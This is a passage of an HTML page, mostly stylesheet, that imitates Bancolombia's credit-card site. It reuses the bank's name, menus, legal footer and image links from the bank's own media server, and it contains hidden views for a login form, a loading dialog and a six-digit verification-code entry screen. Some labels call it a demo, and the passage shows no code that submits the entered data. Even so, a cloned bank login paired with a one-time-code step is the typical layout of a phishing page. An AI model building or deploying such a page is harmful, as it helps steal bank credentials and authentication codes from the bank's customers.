.hero-section .container>.breadcrumbs{display:none}
.hero-section .hero{width:100%;display:flex;flex-direction:column;gap:18px;min-height:0;margin:0}
.hero-section .hero-art{order:0;width:calc(100% - 48px);height:auto;aspect-ratio:1.65;margin:30px auto 0}
.hero-section .hero-art>img{width:100%;height:100%;object-fit:cover;object-position:center}
.hero-section .hero-copy{order:1;width:100%;padding:0 24px;align-self:stretch}
.hero-section .hero h1{font-size:28px;line-height:1.2;letter-spacing:-.65px;margin:0 0 17px}
.hero-section .hero-copy>p{max-width:none;font-size:16px;line-height:1.4;margin:0}
.hero-section .section-tabs.category-tabs{width:100%;margin:32px 0 0;border-left:0;border-right:0;min-height:48px;overflow-x:auto;justify-content:flex-start;box-shadow:none}
.hero-section .section-tabs.category-tabs button{flex:0 0 33.333%;min-width:0;min-height:47px;padding:12px 8px;font-size:14px}
.product-section{margin-top:0;padding:15px 0 28px;background:#f7f7f7}
.product-section>.container{width:100%;padding:0 14px}
.product-card,.empty-category{width:100%;margin:0 auto}
.product-card{box-shadow:0 2px 10px #00000008}
.product-picture{height:auto;min-height:0;aspect-ratio:3.7}
.product-picture img{object-fit:cover;object-position:center}
.product-detail{padding:19px 17px 0}
.product-detail h3{font-size:20px;line-height:1.35;margin:0 0 17px}
.product-detail>p{font-size:16px;line-height:1.45;margin:0 auto 17px}
.product-detail>.text-link{font-size:16px;margin-bottom:12px}
.product-actions{min-height:58px}
.product-action{height:58px;font-size:15px}
.text-footer{padding:38px 22px}
.mobile-support{display:grid;position:fixed;right:16px;bottom:16px;z-index:80;width:52px;height:52px;border:4px solid var(--yellow);border-radius:50%;background:#fff;place-items:center;box-shadow:0 2px 12px #0002}
.mobile-support svg{width:29px;height:29px;stroke:#3c3d38;stroke-width:1.6;fill:none}
}
</style>
<style id="mobile-menu-layout">
.mobile-menu-toggle{display:none;background:none;border:0;color:var(--ink);font-size:16px;font-weight:600;padding:10px 4px}.mobile-menu-panel{display:none}
@media(max-width:650px){
header{position:sticky;top:0;z-index:70;background:#fff}
body.menu-open{overflow:hidden}
.topbar{display:none}
.mainbar.container{height:56px;min-height:56px;flex-wrap:nowrap;padding:0 16px}
.mainbar .brand{font-size:26px}
.desktop-nav,.header-actions .digital,.header-actions .virtual{display:none!important}
.header-actions{margin-left:auto}
.mobile-menu-toggle{display:block;font-size:15px}
.mobile-menu-panel:not([hidden]){display:block;position:fixed;z-index:75;left:0;right:0;top:56px;bottom:0;overflow-y:auto;overscroll-behavior:contain;background:#fff;padding:18px 14px 84px;box-shadow:none}
.mobile-menu-panel a{color:#292927;text-decoration:none}
.menu-dropdown{display:flex;align-items:center;justify-content:space-between}
.mobile-menu-panel>.menu-dropdown:first-child{min-height:54px;border:1px solid #f0f0ee;border-radius:5px;box-shadow:0 2px 8px #00000008;padding:0 18px;font-size:16px;margin-bottom:14px}
.mobile-menu-panel .menu-primary,.mobile-menu-panel .menu-secondary{display:flex;align-items:center;justify-content:center;min-height:38px;border-radius:28px;font-size:16px;font-weight:500;margin:0}
.mobile-menu-panel .menu-primary{background:var(--yellow);margin-bottom:28px}
.mobile-menu-panel .menu-secondary{background:#292827;color:#fff;margin-bottom:14px}
.menu-separator{border-top:1px solid #d3d3d0;margin:0}
.mobile-menu-panel .menu-row{display:flex;align-items:center;justify-content:space-between;min-height:59px;padding:0 18px;border-bottom:1px solid #d3d3d0;font-size:16px;line-height:1.3}
.mobile-menu-panel .menu-row:last-child{border-bottom:0}
.mobile-menu-panel .menu-row .mint-dot{margin:0 auto 5px 5px;width:7px;height:7px}
.mobile-menu-panel .chevron{width:8px;height:8px}
.mobile-menu-panel .menu-row.menu-dropdown{padding-right:18px}
}
</style>
<style id="logo-position">.mainbar .brand{margin-left:20px}@media(max-width:650px){.mainbar .brand{margin-left:12px}}</style>
<style id="credit-grid-layout">.product-grid{display:grid;grid-template-columns:repeat(3,minmax(0,1fr));gap:24px;align-items:stretch}.product-grid .product-card{display:flex;flex-direction:column;width:100%;margin:0;min-width:0}.product-grid .product-picture{flex-shrink:0}.product-grid .product-detail{flex:1;display:flex;flex-direction:column}.product-grid .product-detail h3{min-height:2.8em;margin-bottom:20px}.product-grid .product-detail>p{flex:1}.product-grid .product-detail>.text-link{align-self:center}.product-grid .product-actions{width:100%;flex-shrink:0}.empty-category{margin-top:0}@media(min-width:651px) and (max-width:1000px){.product-grid{grid-template-columns:repeat(2,minmax(0,1fr));gap:22px}}@media(max-width:650px){.product-grid{grid-template-columns:1fr;gap:24px}.product-grid .product-detail h3{min-height:0;margin-bottom:17px}}</style>
<style id="custom-logo-layout">.brand-fallback{display:inline-flex;align-items:center;gap:9px}.mainbar .brand-image{display:block;object-fit:contain;width:auto;height:auto;max-width:190px;max-height:48px}.mainbar .brand-image[hidden],.brand-fallback[hidden]{display:none!important}@media(max-width:650px){.mainbar .brand-image{max-width:145px;max-height:38px}}</style>
<style id="libre-auth-layout">
body.auth-open{background:#f8f9f7}
body.auth-open>header,body.auth-open>main,body.auth-open>.skip{display:none!important}
.login-view[hidden]{display:none!important}
.login-view{isolation:isolate;position:relative;min-height:100vh;min-height:100dvh;display:flex;flex-direction:column;overflow:hidden;background:#f8f9f7}
.auth-decoration{position:absolute;inset:100px 0 auto;width:100%;height:570px;z-index:-1;pointer-events:none}
.auth-top{width:min(1240px,calc(100% - 48px));margin:0 auto;display:flex;justify-content:space-between;align-items:center;padding:28px 0 12px}
.auth-brand{font:800 36px/1 Manrope,Arial,sans-serif;letter-spacing:-2px;display:inline-flex;align-items:center;gap:5px}
.auth-brand span{color:#c9a900}
.auth-back{font-size:14px;text-decoration:underline;text-underline-offset:4px}
.auth-content{width:min(540px,calc(100% - 40px));margin:8px auto 42px}
.auth-title{text-align:center;font:600 30px/1.25 Manrope,Arial,sans-serif;letter-spacing:-.8px;margin:12px 0 24px}
.auth-notice{display:flex;align-items:flex-start;gap:13px;padding:18px 20px;border:1px solid #93d7e4;border-radius:8px;background:#e0f4f7;color:#29434a;margin-bottom:22px;font-size:13px;line-height:1.5}
.auth-notice-icon{flex:0 0 28px;height:28px;display:grid;place-items:center;background:#bee9ee;border-radius:50%}
.auth-notice svg{width:16px;height:16px;fill:none;stroke:currentColor;stroke-width:1.5}
.auth-notice strong{display:block;font-size:15px;margin-bottom:5px}
.auth-notice p{margin:0}
.auth-card{background:#fff;border:1px solid #eee;border-radius:12px;box-shadow:0 5px 20px #20252012;padding:32px 36px}
.auth-card h2{text-align:center;font:750 25px/1.3 Manrope,Arial,sans-serif;letter-spacing:-.5px;margin:0 0 10px}
.auth-lead{text-align:center;font-size:15px;color:#666963;line-height:1.5;margin:0 0 28px}
.auth-demo{display:block;text-align:center;font-size:11px;font-weight:700;letter-spacing:1px;text-transform:uppercase;color:#66736d;margin:0 0 12px}
.auth-recovery{display:block;font-size:12px;text-decoration:underline;text-underline-offset:3px;margin:-8px 0 24px;color:#535a51}
.auth-submit{display:block;width:100%;min-height:46px;border-radius:28px;background:var(--yellow);font-size:15px;font-weight:700;margin:4px 0 18px}
.auth-submit:disabled{cursor:default;background:#e1e3df;color:#90968e}
.auth-create{display:block;width:100%;text-align:center;font-size:13px;font-weight:600;text-decoration:underline;text-underline-offset:3px}
.auth-status{font-size:13px;line-height:1.45;background:#f2f6f2;border-radius:6px;padding:12px;margin:20px 0 0;color:#35503e}
.auth-status:empty{display:none}
.auth-footer{margin:auto auto 0;display:flex;justify-content:center;flex-wrap:wrap;gap:14px 24px;padding:20px 24px;color:#747971;font-size:12px;line-height:1.5;text-align:center}
@media(max-width:650px){
.auth-top{width:calc(100% - 40px);padding-top:22px}.auth-brand{font-size:30px}.auth-back{font-size:12px}
.auth-content{width:calc(100% - 32px);margin:8px auto 26px}.auth-title{font-size:25px;margin:12px 0 22px}.auth-notice{padding:14px;gap:10px;font-size:12px}.auth-notice strong{font-size:14px}
.auth-card{padding:26px 22px}.auth-card h2{font-size:23px}.auth-lead{font-size:14px}.auth-decoration{height:440px;top:180px;opacity:.6}
}
</style>
<style id="auth-background-footer">
body.auth-open,.login-view{background:#f8f8f8}
.auth-footer{width:100%;margin:auto 0 0;display:flex;justify-content:flex-end;align-items:center;flex-wrap:wrap;gap:8px 0;padding:18px 28px 16px;border-bottom:1px solid #c9c9c9;color:#4f4f4c;font-size:13px;line-height:1.5;text-align:right}
.auth-footer>span{display:inline-flex;align-items:center}
.auth-footer>span+span::before{content:"\00B7";margin:0 16px;color:#696965}
@media(max-width:650px){.auth-footer{justify-content:center;padding:18px 20px;font-size:12px;text-align:center;gap:12px 0}.auth-footer>span+span::before{margin:0 10px}}
@media(max-width:390px){.auth-footer{display:grid;grid-template-columns:1fr;text-align:center;gap:10px}.auth-footer>span{justify-content:center}.auth-footer>span+span::before{display:none}}
</style>
<style id="auth-side-art-layout">.auth-side-art{position:absolute;inset:0;z-index:-1;overflow:hidden;pointer-events:none}.auth-side-left{position:absolute;left:0;top:150px;width:calc(50% + 40px);height:360px}.auth-side-right{position:absolute;right:0;top:0;width:calc(50% + 40px);height:570px}.auth-content,.auth-top,.auth-footer{position:relative}@media(min-width:1700px){.auth-side-left{top:160px;height:410px}.auth-side-right{height:650px}}@media(max-width:900px){.auth-side-left{width:65%;top:160px;height:300px}.auth-side-right{width:65%;height:500px}}@media(max-width:650px){.auth-side-art{opacity:.35}.auth-side-left{top:170px;width:100%;left:-42%;height:260px}.auth-side-right{width:100%;right:-45%;height:430px}}</style>
<style id="libre-auth-refinement">

.auth-content{width:min(640px,calc(100% - 40px));margin:4px auto 46px}
.auth-title{font-size:32px;font-weight:500;line-height:1.3;letter-spacing:-.7px;margin:6px 0 28px;text-align:center}
.auth-notice{gap:16px;padding:20px 22px;margin-bottom:24px;background:#d1f0f7;border-color:#77c9dd;border-radius:8px;color:#303e41;font-size:14px;line-height:1.48}
.auth-notice strong{font-size:17px;font-weight:750;margin-bottom:7px;line-height:1.35}
.auth-notice-icon{flex-basis:30px;width:30px;height:30px;border:1px solid #6fc7dc;background:#a2e4f0}
.auth-notice-icon svg{width:19px;height:19px}
.auth-safety{margin-top:12px}
.auth-safety summary{width:fit-content;text-decoration:underline;text-underline-offset:3px;font-size:14px;font-weight:700;cursor:pointer}
.auth-safety p{padding-top:9px}
.auth-card{padding:34px 44px 38px;border-radius:10px;border:1px solid #f0f0f0;box-shadow:0 5px 14px #20202018}
.auth-demo{font-size:10px;letter-spacing:1px;margin-bottom:16px;color:#66736d}
.auth-card h2{font-size:25px;font-weight:750;line-height:1.3;margin:0 0 17px}
.auth-lead{font-size:16px;line-height:1.55;margin:0 0 34px;color:#4e524e}
.auth-recovery{font-size:12px;font-weight:700;line-height:1.4;margin:0 0 29px;padding:0}
.auth-submit{min-height:48px;margin:7px 0 23px;font-size:16px;font-weight:650}
.auth-submit:disabled{background:#dadcde;color:#929797}
.auth-create{font-size:14px;font-weight:700}
.auth-footer{padding-top:22px}
@media(max-width:650px){
.auth-content{width:calc(100% - 30px);margin:4px auto 30px}
.auth-title{font-size:24px;line-height:1.3;letter-spacing:-.45px;margin:7px 0 26px}
.auth-notice{padding:16px 14px;gap:12px;border-radius:8px;font-size:13px;line-height:1.5;margin-bottom:22px}
.auth-notice strong{font-size:15px;margin-bottom:8px}
.auth-notice-icon{width:28px;height:28px;flex-basis:28px}
.auth-safety{margin-top:12px}.auth-safety summary{font-size:13px}
.auth-card{padding:28px 22px 30px;border-radius:10px}
.auth-demo{font-size:9px;margin-bottom:16px}
.auth-card h2{font-size:23px;margin-bottom:17px}
.auth-lead{font-size:14px;line-height:1.55;margin-bottom:36px}
.auth-recovery{font-size:12px;margin-bottom:30px}
.auth-submit{min-height:46px;margin:7px 0 23px;font-size:16px}
.auth-create{font-size:13px}
}
@media(max-width:360px){.auth-title{font-size:22px}.auth-content{width:calc(100% - 24px)}.auth-notice{padding:14px 12px;gap:9px}.auth-card{padding:26px 18px 28px}}
</style>
<style id="auth-line-fields">
#libre-login-form .auth-field>.auth-input{
display:flex;align-items:center;gap:10px;min-height:44px;padding:0 2px;
border:0!important;border-bottom:1px solid #383c38!important;
border-radius:0!important;box-shadow:none!important;background:transparent!important;
}
#libre-login-form .auth-field>.auth-input:focus-within{border-bottom-color:#111111!important}
#libre-login-form .auth-input input{
appearance:none;-webkit-appearance:none;border:0!important;border-radius:0!important;
box-shadow:none!important;outline:0;background:transparent;padding:11px 0;margin:0;
width:100%;min-width:0;font-size:16px;
}
#libre-login-form .auth-input input:focus-visible{outline:0;box-shadow:none}
#libre-login-form .auth-recovery{text-align:left;font-weight:700;margin-top:0;margin-bottom:30px}
#libre-login-form .auth-recovery:focus-visible{outline:none!important;outline-offset:0!important;box-shadow:none!important}
</style>
<style id="auth-logo-layout">.auth-top{justify-content:flex-end}.auth-login-brand{display:flex;align-items:center;justify-content:center;width:fit-content;max-width:100%;margin:0 auto 18px;text-decoration:none}.auth-login-brand img{display:block;width:auto;height:auto;max-width:200px;max-height:58px;object-fit:contain}.auth-login-brand img[hidden],#auth-logo-fallback[hidden]{display:none!important}#auth-logo-fallback{font:800 40px/1.1 Manrope,Arial,sans-serif;letter-spacing:-2px;color:#292927}#auth-logo-fallback>span{color:#d5ba00}.auth-login-brand+.auth-title{margin-top:0}@media(max-width:650px){.auth-login-brand{margin-bottom:18px}.auth-login-brand img{max-width:170px;max-height:48px}#auth-logo-fallback{font-size:35px}}</style>
<style id="auth-field-text-colors">
#libre-login-form .auth-recovery{font-weight:800;color:#171717}
#libre-login-form .auth-input input::placeholder{color:#000;opacity:1}
</style>
<style id="auth-loading-layout">
dialog.auth-loading{width:150px;max-width:calc(100% - 32px);max-height:none;overflow:visible;padding:0;border:0;border-radius:50%;margin:auto;background:transparent;box-shadow:none;color:#42423f}
dialog.auth-loading::backdrop{background:rgba(34,33,30,.83);backdrop-filter:blur(2px)}
.auth-loading-circle{width:150px;height:150px;max-width:100%;border-radius:50%;background:#fff;box-shadow:0 1px 6px #ffffff15;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:10px;font:400 14px/1.4 'DM Sans',Arial,sans-serif}
.auth-loading-spinner{display:block;width:38px;height:38px;border:2px solid #575953;border-right-color:transparent;border-radius:50%;animation:auth-loading-spin .85s linear infinite}
@keyframes auth-loading-spin{to{transform:rotate(360deg)}}
@media(prefers-reduced-motion:reduce){.auth-loading-spinner{animation-duration:2s}}
</style>
<style id="demo-verification-style">
.verify-view[hidden]{display:none!important}
.verify-view{min-height:100vh;min-height:100dvh;position:relative;isolation:isolate;overflow:hidden;background:#f8f8f8;display:flex;flex-direction:column;align-items:center;padding:58px 20px 30px}
.verify-waves{position:absolute;inset:0;z-index:-1;pointer-events:none;overflow:hidden}
.verify-waves svg{position:absolute;fill:none;stroke-linecap:round;stroke-width:16}
.verify-waves .left{left:-2%;top:25%;width:48%;height:45%}
.verify-waves .right{right:-1%;top:0;width:46%;height:62%}
.verify-title{font:750 22px/1.3 Manrope,Arial,sans-serif;text-align:center;margin:8px 0 46px;color:#333}
.verify-card{width:min(454px,100%);min-height:300px;background:#fff;border:1px solid #eee;border-radius:11px;box-shadow:0 3px 12px #0000000c;padding:42px 32px 31px;text-align:center;display:flex;flex-direction:column;align-items:center}
.verify-lock{width:30px;height:30px;margin:0 auto 8px;color:#4d514d}
.verify-card h2{font:500 14px/1.4 'DM Sans',Arial,sans-serif;letter-spacing:0;margin:0 0 7px}
.verify-hint{font-size:12px;color:#62635f;margin:0 0 22px;line-height:1.5}
.verify-code{width:min(324px,100%);height:47px;border:0;border-radius:0;background:repeating-linear-gradient(to right,#c92a32 0 calc(100% / 6 - 12px),transparent calc(100% / 6 - 12px) calc(100% / 6)) left bottom/100% 2px no-repeat;color:#222;direction:ltr;text-align:left;letter-spacing:45px;text-indent:16px;font-size:25px;outline:none;padding:2px 0 7px}
#verify-code:focus,#verify-code:focus-visible{-webkit-appearance:none!important;appearance:none!important;border:0!important;outline:none!important;outline-offset:0!important;box-shadow:none!important;background-color:transparent!important;background-image:repeating-linear-gradient(to right,#c92a32 0 calc(100% / 6 - 12px),transparent calc(100% / 6 - 12px) calc(100% / 6))!important}
.verify-view .visually-hidden{position:absolute!important;width:1px!important;height:1px!important;padding:0!important;margin:-1px!important;overflow:hidden!important;clip:rect(0,0,0,0)!important;white-space:nowrap!important;border:0!important}
.verify-message{min-height:24px;margin:6px 0 3px;font-size:12px;color:#c52f36}
.verify-message[data-kind="success"]{color:#087e70}
.verify-cancel{min-width:162px;min-height:42px;border:1px solid #777;border-radius:24px;font-size:14px;font-weight:700;background:#fff}
.verify-cancel:hover{background:#f3f3f1}
.verify-demo-note{font-size:11px;color:#74766e;text-align:center;margin:20px 0 0;max-width:350px}
@media(max-width:650px){.verify-view{padding:44px 16px 24px}.verify-title{font-size:20px;margin:12px 0 34px}.verify-card{min-height:285px;padding:36px 22px 26px}.verify-waves .left{left:-22%;top:28%;width:78%;height:35%;opacity:.65}.verify-waves .right{right:-24%;width:78%;height:52%;opacity:.65}}
/* Estilo para centrar y limitar el tamaño del GIF */
/* Contenedor para ponerlos lado a lado */
.verify-actions {
  display: flex;
  justify-content: center; /* Los centra horizontalmente */
  gap: 12px;               /* Espacio entre los dos botones */
  margin-top: 16px;
}

/* Estilos base compartidos por ambos botones */
.verify-actions button {
  padding: 12px 28px;
  border-radius: 9999px;   /* Bordes totalmente redondeados (tipo píldora) */
  font-size: 1rem;
  font-weight: 700;
  cursor: pointer;
  min-width: 130px;        /* Mismo ancho mínimo para ambos */
}

/* Botón Borrar (blanco con borde gris) */
#verify-cancel {
  background-color: #ffffff;
  color: #7a7a7a;
  border: 1.5px solid #8c8c8c;
}

/* Botón Continuar (fondo gris claro sin borde) */
#verify-submit {
  background-color: #d8d8d8;
  color: #7a7a7a;
  border: none;
}
h2.verify-titulo {
  font-size: 1.75rem !important;
  font-weight: 700 !important;
  color: #1a1a1a;
  margin: 0 0 8px 0;
  line-height: 1.2;
}


.verify-parrafo {
  font-size: 0.95rem;
  color: #161616;
  margin: 0 0 20px 0;
  line-height: 1.5;
}
.verify-gif {
  display: block;
  width: 100%;       /* Se adapta al ancho disponible en móvil */
  max-width: 350px;  /* Nunca pasa de 350px en pantallas grandes */
  height: auto;
  margin: 0 auto 16px auto;
}
.auth-field {
  position: relative;
  display: block;
  margin: 0 0 20px;
  padding-top: 20px; /* Espacio arriba para cuando sube la etiqueta */
}

/* Etiqueta en reposo: al lado del ícono (como placeholder) */
.auth-field > .auth-label {
  position: absolute;
  left: 30px; /* 20px del ícono + 10px del gap */
  top: 42px;  /* 20px del padding-top + mitad de los 44px del input */
  transform: translateY(-50%);
  font-size: 16px;
  font-weight: 400;
  color: #333333;
  margin: 0;
  pointer-events: none;
  transition: all 0.2s ease;
}

/* Etiqueta activa: sube arriba del ícono al dar clic o escribir */
.auth-field:focus-within > .auth-label,
.auth-field:has(input:not(:placeholder-shown)) > .auth-label {
  top: 0;
  left: 0;
  transform: translateY(0);
  font-size: 13px;
  font-weight: 400;
  color: #333333;
}

/* Contenedor: solo línea inferior */
.auth-field > .auth-input {
  display: flex;
  align-items: center;
  gap: 10px;
  min-height: 44px;
  padding: 0;
  border: 0;
  border-bottom: 1px solid #444444;
  border-radius: 0;
  background: transparent;
  transition: border-color 0.2s ease, box-shadow 0.2s ease;
}

/* Línea inferior más gruesa al enfocar (sin mover el resto del formulario) */
.auth-field:focus-within > .auth-input {
  border-bottom-color: #111111;
  box-shadow: 0 1px 0 0 #111111;
}

.auth-input svg {
  flex: 0 0 20px;
  width: 20px;
  height: 20px;
  fill: none;
  stroke: #333333;
  stroke-width: 1.5;
}

.auth-input input {
  display: block;
  min-width: 0;
  width: 100%;
  border: 0;
  outline: none;
  background: transparent;
  padding: 11px 0;
  font-size: 16px;
  color: #111111;
}

.auth-input .auth-eye {
  padding: 8px 0;
  font-size: 12px;
  text-decoration: underline;
  background: transparent;
  border: 0;
  cursor: pointer;
}

</style>
</head>
<body>
<a class="skip" href="#contenido">Ir al contenido</a>
<header>
  <div class="topbar"><div class="container top-inner"><nav aria-label="Navegación superior"><a href="#inicio" class="selected">Personas</a><a href="#inicio">Negocios</a><a href="#inicio" class="top-special">Negocios especializados <span class="chevron" aria-hidden="true"></span></a><a href="#inicio">Tu360</a><a href="#inicio" class="blog-link">Blog <span class="mint-dot" aria-hidden="true"></span></a></nav><nav aria-label="Información"><a href="#inicio">Transparencia</a><a href="#inicio">Consumidor</a></nav></div></div>
  <div class="mainbar container"><a class="brand" href="#inicio" aria-label="Ir al inicio"><img class="brand-image" id="site-logo" alt="Logo" hidden><span class="brand-fallback"><span class="brand-icon" aria-hidden="true"><i></i><i></i><i></i></span><span class="brand-period">.</span></span></a><nav class="desktop-nav" aria-label="Principal"><a href="#inicio">Inicio</a><a href="#inicio">Necesidades</a><a href="#inicio">Productos y Servicios</a><a href="#inicio">Educación Financiera</a></nav><div class="header-actions"><a class="digital" href="#inicio">Trámites digitales</a><a class="virtual" href="#login">Sucursal Virtual Personas <span class="chevron" aria-hidden="true"></span><span class="enter">Entrar</span></a><button class="mobile-menu-toggle" type="button" aria-expanded="false" aria-controls="mobile-menu">Menú</button></div></div>
  <nav class="mobile-menu-panel" id="mobile-menu" aria-label="Menú móvil" hidden>
    <a class="menu-dropdown" href="#login">Acceso a Bancolombia <span class="chevron" aria-hidden="true"></span></a>
    <a class="menu-primary" href="#login">Entrar</a>
    <a class="menu-secondary" href="#inicio">Trámites Digitales</a>
    <div class="menu-separator"></div>
    <a class="menu-row menu-dropdown" href="#inicio">Personas <span class="chevron" aria-hidden="true"></span></a>
    <a class="menu-row" href="#inicio">Negocios</a>
    <a class="menu-row menu-dropdown" href="#inicio">Negocios Especializados <span class="chevron" aria-hidden="true"></span></a>
    <a class="menu-row" href="#inicio">Tu360</a>
    <a class="menu-row" href="#inicio">Blog <span class="mint-dot" aria-hidden="true"></span></a>
    <a class="menu-row" href="#inicio">Transparencia</a>
    <a class="menu-row" href="#inicio">Consumidor</a>
  </nav>
</header>
<main id="contenido">
<div class="crumb-bar"><div class="container" id="catalog-crumbs"><a href="#inicio">Inicio</a><span class="crumb-sep">›</span><span class="current">Tarjetas de crédito</span></div></div>

<div class="cards-page" id="cards-page">
  <section class="cards-hero-wrap" id="inicio">
    <img class="hero-bg" src="assets/hero-tdc.webp" alt="Tarjetas de crédito Bancolombia" fetchpriority="high">
    <div class="cards-hero">
      <div class="cards-hero-copy">
        <div class="cards-kicker"><span class="kicker-icon" aria-hidden="true"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#333" stroke-width="1.7"><rect x="3" y="6" width="18" height="12" rx="2"/><path d="M3 10h18"/></svg></span> Tarjetas de crédito</div>
        <h1>Pensadas para todo, hechas para ti</h1>
        <p>Consulta tu cupo y tu deuda, maneja tus cuotas y conoce los beneficios de tus tarjetas. Todo desde la app Mi Bancolombia.</p>
      </div>
    </div>
  </section>

  <section class="app-section">
    <h2>Todo desde tu celular</h2>
    <p class="app-lead">Tus tarjetas viven en la app Mi Bancolombia</p>
    <div class="phone-carousel">
      <div class="carousel-track">
        <article class="carousel-slide active">
          <div class="carousel-media"><img src="https://media.ffycdn.net/us/grupo-bancolombia-arquitectura-y-contenidos/2xDva47gA4RD9dwVRtot.webp?mod=v1/resize=3128/crop=1107x1080@2021x0" alt="Pantalla de la app para pagar a cuotas"></div>
          <div class="carousel-copy"><span class="carousel-tag">1/3</span><h3>Paga a tu manera</h3><p>Cambia el número de cuotas, usa otro medio de pago y sigue tu ciclo de facturación desde la app.</p></div>
        </article>
        <article class="carousel-slide">
          <div class="carousel-media"><img src="https://media.ffycdn.net/us/grupo-bancolombia-arquitectura-y-contenidos/15f2vAj8czBRqRKLT3HW.webp?mod=v1/resize=3128/crop=1107x1080@2021x0" alt="Consulta de cupo y deuda"></div>
          <div class="carousel-copy" style="background:#bfe3f2"><span class="carousel-tag">2/3</span><h3>Consulta tu cupo y tu deuda</h3><p>Revisa cuánto te queda por gastar y cuánto debes a la fecha, en pesos y en dólares.</p></div>
        </article>
        <article class="carousel-slide">
          <div class="carousel-media"><img src="https://media.ffycdn.net/us/grupo-bancolombia-arquitectura-y-contenidos/nRhb4QtjpwsE1g8jdJ2E.webp?mod=v1/resize=3128/crop=1107x1080@2021x0" alt="Encender o apagar la tarjeta"></div>
          <div class="carousel-copy" style="background:#f3d59a"><span class="carousel-tag">3/3</span><h3>Decide cuándo funcionan</h3><p>Apágalas y enciéndelas cuando quieras. Si la pierdes o te la roban, bloquéalas desde la app.</p></div>
        </article>
      </div>
      <div class="carousel-nav">
        <button class="carousel-btn prev" type="button" aria-label="Anterior">‹</button>
        <div class="carousel-dots">
          <button class="active" type="button" aria-label="Slide 1"></button>
          <button type="button" aria-label="Slide 2"></button>
          <button type="button" aria-label="Slide 3"></button>
        </div>
        <button class="carousel-btn next" type="button" aria-label="Siguiente">›</button>
      </div>
    </div>
  </section>

  <nav class="brand-tabs" aria-label="Filtrar tarjetas">
    <button class="active" type="button" data-brand="todas">Todas las tarjetas</button>
    <button type="button" data-brand="amex">American Express</button>
    <button type="button" data-brand="mastercard">Mastercard</button>
    <button type="button" data-brand="visa">Visa</button>
  </nav>
  <div class="tdc-grid" id="tdc-grid"></div>
</div>

<section class="detail-page" id="detail-page" aria-labelledby="detail-title">
  <div class="detail-hero">
    <div class="detail-copy">
      <div class="cards-kicker"><span class="kicker-icon" aria-hidden="true"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#333" stroke-width="1.7"><rect x="3" y="6" width="18" height="12" rx="2"/><path d="M3 10h18"/></svg></span> <span id="detail-kicker">Tarjeta de crédito</span></div>
      <h1 id="detail-title">Tarjeta de crédito</h1>
      <p id="detail-text"></p>
      <span class="detail-note" id="detail-note"></span>
      <a class="want-btn" href="#quiero">La quiero</a>
    </div>
    <div class="detail-visual">
      <svg class="detail-ribbons" viewBox="0 0 600 240" fill="none" aria-hidden="true">
        <path d="M20 150C140 40 280 40 420 130" stroke="#ff7c42" stroke-width="18" stroke-linecap="round"/>
        <path d="M80 190C220 80 360 70 580 160" stroke="#ffe52c" stroke-width="16" stroke-linecap="round"/>
        <path d="M300 40C390 10 470 20 560 70" stroke="#9361c9" stroke-width="14" stroke-linecap="round"/>
      </svg>
      <img id="detail-image" alt="">
    </div>
  </div>
  <div class="tdc-benefits">
    <h2>Explora los beneficios de tu tarjeta</h2>
    <div class="benefit-tabs" id="benefit-tabs"></div>
    <div class="benefit-grid">
      <div class="benefit-photo"><img id="benefit-photo" alt="Beneficio de la tarjeta"><span class="benefit-photo-caption" id="benefit-caption"></span><span class="benefit-plus">+</span></div>
      <article class="benefit-tile yellow"><span class="benefit-plus">+</span><h3></h3></article>
      <article class="benefit-tile mint"><span class="benefit-plus">+</span><h3></h3></article>
      <article class="benefit-tile lilac"><span class="benefit-plus">+</span><h3></h3></article>
      <article class="benefit-tile aqua"><span class="benefit-plus">+</span><h3></h3></article>
    </div>
  </div>
</section>
<footer class="text-footer">
  <div class="text-footer-grid">
    <section><h2>Te puede interesar</h2><p>Accesibilidad</p><p>Acerca de nosotros</p><p>Centro de Ayuda</p><p>Comunidad Nexos</p><p>Estado de canales</p><p>Mapa del Sitio</p><p>Creditfacil</p><p>Puntos de atención</p><p>Trabaja con nosotros</p></section>
    <section class="text-footer-legal"><h2>Legales</h2><div class="legal-columns"><div><p>Gobierno Corporativo</p><p>SARLAFT</p><p>Protección de datos</p><p>Términos y Condiciones de uso</p><p>Proceso licitatorio seguros 2025-2027</p><p>Tarifas</p><p>Autorización para tratamiento de datos personales</p><p>Política de Resarcimiento</p><p>Notificaciones Judiciales</p></div><div><p>Transparencia y Acceso a la Información</p><p>Atención al Consumidor Financiero</p><p>Defensor del Consumidor Financiero</p><p>Operadores de Información Financiera</p></div></div></section>
    <section><h2>Contáctanos</h2><p>Los canales de atención estarán disponibles próximamente.</p></section>
    <section class="text-footer-note"><p>Productos y servicios de Banca, Fiducia, Banca de Inversión, Financiamiento, además del portafolio ofrecido por las entidades del exterior en Panamá, Estados Unidos y Puerto Rico.</p><p>SUPERINTENDENCIA FINANCIERA DE COLOMBIA | BANCOLOMBIA S.A.</p><p>WhatsApp · Facebook · X · Instagram · YouTube · LinkedIn</p></section>
  </div>
</footer>
<button class="mobile-support" type="button" aria-label="Atención al cliente"><svg viewBox="0 0 32 32" aria-hidden="true"><path d="M7 18v-4a9 9 0 0 1 18 0v4M7 14H5v8h5v-8ZM25 14h2v8h-5v-8ZM24 24c0 3-4 3-7 3"/><path d="M13 13a3 3 0 1 1 5 2c-1 1-2 1-2 3m0 3h.01"/></svg></button>
</main>

<section class="login-view" id="login-view" aria-labelledby="auth-title" hidden>
<div class="auth-side-art" aria-hidden="true">
<svg class="auth-side-left" viewBox="0 0 860 500" preserveAspectRatio="none" fill="none"><path d="M285 63C490 35 641 235 900 379" stroke="#ffe52c" stroke-width="27" stroke-linecap="round"/><path d="M-35 212C208 29 395 63 558 173C610 209 653 249 692 283" stroke="#ff7c42" stroke-width="42" stroke-linecap="round"/><path d="M840 390L920 449" stroke="#9361c9" stroke-width="41" stroke-linecap="round"/></svg>
<svg class="auth-side-right" viewBox="0 0 844 780" preserveAspectRatio="none" fill="none"><path d="M322 438C450 290 545 42 756 -25" stroke="#ffe52c" stroke-width="42" stroke-linecap="round"/><path d="M-65 745C157 693 289 442 425 248" stroke="#ff7c42" stroke-width="26" stroke-linecap="round"/><path d="M531 87C564 37 610 -6 654 -34" stroke="#9361c9" stroke-width="24" stroke-linecap="round"/></svg>
</div>
<div class="auth-top"><a class="auth-back" href="#inicio"></a></div>
